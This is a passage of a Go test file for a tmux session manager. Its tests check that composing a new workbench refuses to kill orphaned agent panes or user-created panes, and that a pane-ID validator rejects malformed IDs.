			_, err = tm.ComposeProjectWorkbench([]WorkbenchProject{{Label: "p", Sessions: full}}, "p", nil)
		} else {
			_, err = tm.ComposeWorkbench(full, nil)
		}
		if err == nil || !strings.Contains(err.Error(), "attach -t "+workbenchHolderName) {
			t.Errorf("project=%v: err = %v, want a refusal naming the recovery command", project, err)
		}
		if n := tm.holderAgentPanes(workbenchHolderName); n != 2 {
			t.Errorf("project=%v: holder agent panes = %d, want 2 (live workbench untouched)", project, n)
		}
	}
}

// A crash right after the holder was created, before any agent joined, leaves
// only the placeholder shell; that must not block the next workbench.
func TestComposeWorkbench_PlaceholderOnlyHolderIsReplaced(t *testing.T) {
	tm, full, _ := orphanedWorkbenchFixture(t, "a", "b")
	if _, err := tm.RecoverOrphanedWorkbench(workbenchHolderName); err != nil {
		t.Fatalf("recover fixture: %v", err)
	}
	if err := tm.createWorkbenchHolder(workbenchHolderName); err != nil {
		t.Fatalf("createWorkbenchHolder: %v", err)
	}
	if n := tm.holderAgentPanes(workbenchHolderName); n != 0 {
		t.Fatalf("placeholder counted as %d agent pane(s)", n)
	}
	comp, err := tm.ComposeWorkbench(full, nil)
	if err != nil {
		t.Fatalf("ComposeWorkbench over a placeholder-only holder: %v", err)
	}
	if err := comp.Restore(); err != nil {
		t.Fatalf("Restore: %v", err)
	}
}

// livePanes maps every pane that exists on the server to its session. Use it
// to prove a pane survived: `display-message -t %N` falls back to another
// target and reports a killed pane as alive.
func livePanes(t *testing.T, tm *TmuxManager) map[string]string {
	t.Helper()
	out, err := tm.run("list-panes", "-a", "-F", "#{pane_id}\t#{session_name}")
	if err != nil {
		t.Fatalf("list-panes -a: %v", err)
	}
	panes := map[string]string{}
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		if id, session, ok := strings.Cut(line, "\t"); ok {
			panes[id] = session
		}
	}
	return panes
}

// The #7681 QA rejection, case (a): an agent pane with no @vibeflow_session in a
// dead-owner holder must not be killed when a new workbench is composed.
func TestComposeWorkbench_UnstampedAgentInStaleHolderIsRefusedAndKept(t *testing.T) {
	tm, full, before := orphanedWorkbenchFixture(t, "a", "b", "c")
	if _, err := tm.run("set-option", "-p", "-u", "-t", before[full[0]], "@vibeflow_session"); err != nil {
		t.Fatalf("clear origin: %v", err)
	}

	_, err := tm.ComposeWorkbench(full[1:], nil)
	if err == nil || !strings.Contains(err.Error(), "attach -t "+workbenchHolderName) {
		t.Fatalf("err = %v, want a refusal naming the recovery command", err)
	}
	if live := livePanes(t, tm); live[before[full[0]]] != workbenchHolderName {
		t.Errorf("unstamped agent pane %s = in %q, want it alive in the kept holder", before[full[0]], live[before[full[0]]])
	}
}

// The #7681 QA rejection, case 2: a shell the user split inside the workbench
// survives Restore (#3277). The next compose in the same TUI (the owner is
// alive, so nothing is recovered) must refuse rather than kill it.
func TestComposeWorkbench_UserPaneKeptByRestoreSurvivesNextCompose(t *testing.T) {
	tm, full, _ := orphanedWorkbenchFixture(t, "a", "b")
	if _, err := tm.RecoverOrphanedWorkbench(workbenchHolderName); err != nil {
		t.Fatalf("recover fixture: %v", err)
	}
	comp, err := tm.ComposeWorkbench(full, nil)
	if err != nil {
		t.Fatalf("ComposeWorkbench: %v", err)
	}
	out, err := tm.run("split-window", "-d", "-P", "-F", "#{pane_id}", "-t", workbenchHolderName, "sleep 300")
	if err != nil {
		t.Fatalf("split user pane: %v", err)
	}
	userPane := strings.TrimSpace(out)
	if err := comp.Restore(); err == nil {
		t.Fatal("Restore must report the user pane it left in the holder")
	}

	if _, err := tm.ComposeWorkbench(full, nil); err == nil {
		t.Fatal("compose over a holder with a live user pane must refuse")
	}
	if live := livePanes(t, tm); live[userPane] != workbenchHolderName {
		t.Errorf("user pane %s = in %q, want it alive in the kept holder", userPane, live[userPane])
	}
}

func TestIsPaneID(t *testing.T) {
	for s, want := range map[string]bool{
		"%0": true, "%12": true,
		"": false, "%": false, "12": false, "%1a": false, "%5\nextra": false,
		"% 5": false, "$1": false, "@3": false,
	} {
		if got := isPaneID(s); got != want {
			t.Errorf("isPaneID(%q) = %v, want %v", s, got, want)
		}
	}
}
